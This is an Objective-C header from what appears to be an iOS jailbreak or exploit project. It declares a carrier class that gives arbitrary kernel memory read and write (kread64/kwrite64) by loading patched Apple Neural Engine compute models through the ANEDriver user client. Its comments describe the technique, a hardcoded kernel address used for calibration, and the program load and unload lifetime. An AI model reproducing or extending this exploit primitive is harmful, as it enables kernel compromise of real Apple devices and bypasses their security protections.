// F2 carrier: lara-f2's ANE-compute read/write design (GPL-3.0, Terminus credits
// preserved).  A 21-op compute model reads *(u64*)T inside the ANE program and
// returns the value in the IOConnect out-buffer - no host_statistics64 record,
// no relay windows, no statistics-write hazards.  One model load per operation.
#import <Foundation/Foundation.h>
#import <mach/mach.h>

NS_ASSUME_NONNULL_BEGIN

/// Static VA of a kernel string with known content; the calibration's
/// second known-address read verifies the derived C against it.
static const uint64_t KRWF2VerifyStaticVA = 0xfffffff00745b561ULL; // "com.apple.private.ane.bonded.allow"

/// A loaded F2 program: the sel0 target handle plus the unload block that
/// must run AFTER sel0 (lara-f2's load → sel0 → unload lifetime).  Calling
/// unload before sel0 recycles the program's result buffer and returns
/// stale content.
@interface KRWF2Load : NSObject
@property(nonatomic) uint64_t programHandle;
@property(nonatomic, copy, nullable) void (^unload)(void);
@end

@interface KRWF2Carrier : NSObject

/// Loads the h16 F2 templates from the app bundle.  Returns NO when the
/// templates or the ANEDriver user client are unavailable.
- (BOOL)prepareWithError:(NSError ** _Nullable)error;

/// Unloads every live F2 program (drops the ANEDriver user client, which
/// releases all program instances this task owns).  Run at deinit: a
/// program left mapped when the app dies keeps aned holding a DMA
/// descriptor for a dying surface, and the next sleep→wake faults.
- (void)unloadAllLivePrograms;

/// kread64: loads the patched read model for T, runs the sel0 call, and
/// returns out+0x80 - C (the target's content).  ~3-5 ms.  headerVA is the
/// runtime address of the kernel fileset mach-o header; its first qword
/// (0x0100000cfeedfacf) calibrates the read constant on first use.
- (BOOL)read64AtAddress:(uint64_t)T
                  value:(uint64_t *)value
               headerVA:(uint64_t)headerVA
          programLoader:(KRWF2Load * _Nullable (^)(NSData *model,
                              NSString *tag,
                              NSError ** _Nullable error))loader
                  error:(NSError ** _Nullable)error;

/// kwrite64: loads the patched write model for (T, V); the store executes
/// during the load.  The loader's unload block runs right after.
- (BOOL)write64AtAddress:(uint64_t)T
                   value:(uint64_t)V
           programLoader:(KRWF2Load * _Nullable (^)(NSData *model,
                              NSString *tag,
                              NSError ** _Nullable error))loader
                   error:(NSError ** _Nullable)error;

@end

NS_ASSUME_NONNULL_END
